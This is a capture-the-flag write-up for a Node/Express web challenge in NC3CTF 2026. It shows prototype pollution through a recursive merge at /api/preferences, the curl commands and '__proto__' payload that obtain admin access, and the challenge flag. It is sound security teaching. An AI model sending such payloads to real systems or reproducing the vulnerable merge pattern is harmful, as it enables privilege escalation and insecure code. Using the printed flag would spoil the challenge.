# Ønskeseddel-Portalen 1: Kontrolrummet — writeup

| | |
| --- | --- |
| CTF | NC3CTF 2026 |
| CTFd id | 19 |
| Category | Web (tag medium) |
| Difficulty | medium |
| Points | 1000 (dynamic) |
| Flag | `NC3{nissen_blev_julemand_via___proto__}` |

## Premise

A Node/Express wish-list portal ("Nissens helt sikre ønskeseddel-portal") where every nisse
registers, saves preferences, and only Santa may enter the control room at `/admin`. The
attachment is the whole app: `app.js` (575 lines), `wrapdata/`, `flag_admin.txt`,
`flag_server.txt`, a `Dockerfile` running `node:24-alpine` as `node`, and
`compose.yaml` publishing port 1337. Only two dependencies: express 5 and express-session 1.

## Instance

```sh
./bin/ctf instance 19 create
# connection_strings: https://onskeseddel-portalen-<hash>-ctf.challs.challenges-nc3ctf.dk
```

One instance covers both parts of the pair; part 2 reuses this instance.

## The gate

```js
function requireAdmin(req, res, next) {
  if (!req.session.user) return res.status(401).json({ error: '...' });
  if (!req.session.user.isAdmin) return res.status(403).json({ error: 'Kun Julemanden må kigge her!' });
  next();
}
```

Registered users are `{ username, password, prefs }`, so no account carries `isAdmin`. The
way in is the preferences endpoint:

```js
app.post('/api/preferences', requireLogin, (req, res) => {
  const body = req.body;                        // express.json()
  ...
  merge(req.session.user.prefs, body);          // recursive merge
});
```

`merge` walks the submitted object with `for (const key in source)` and recurses when both
sides are objects. `JSON.parse` keeps `__proto__` as an **own enumerable** property, so
`for...in` yields it, and `target['__proto__']` is `Object.prototype`, an object. The
recursion therefore writes the submitted keys onto `Object.prototype`.

Sending `{"__proto__":{"isAdmin":true}}` puts `isAdmin` on `Object.prototype`, so every object
in the process — including the session user — reports `isAdmin`. `/admin` then renders the
flag from `flag_admin.txt`.

## Solve

```bash
H=onskeseddel-portalen-<hash>-ctf.challs.challenges-nc3ctf.dk
curl -s -c jar -X POST -H 'Content-Type: application/json' \
     -d '{"username":"nisse1","password":"hemmelig1"}' https://$H/register
curl -s -b jar -X POST -H 'Content-Type: application/json' \
     -d '{"__proto__":{"isAdmin":true}}' https://$H/api/preferences
curl -s -b jar https://$H/admin | grep -o 'NC3{[^}]*}'
```

```
NC3{nissen_blev_julemand_via___proto__}
```

Verified on instance `onskeseddel-portalen-161e97b02449d656-ctf`.

## What mattered

- The portal's "dejlige indstillingsmuligheder" are the whole attack surface: one recursive
  merge of a JSON body into a server-side object.
- `__proto__` surviving `JSON.parse` as an own property is what makes `for...in` hand it to
  the merge.
- The gate reads `isAdmin` off the user object, and prototype lookup means one polluted
  prototype promotes every user.

## Artifacts

- App source: `challenges/Ønskeseddel_Portalen_1_Kontrolrummet/work/web_onskeseddel-portalen/app.js`
- Package: `challenges/Ønskeseddel_Portalen_1_Kontrolrummet/raw/web_onskeseddel-portalen.zip`
- Companion: `challenges/Ønskeseddel_Portalen_2_Indpakningsmaskinen/writeup.md`
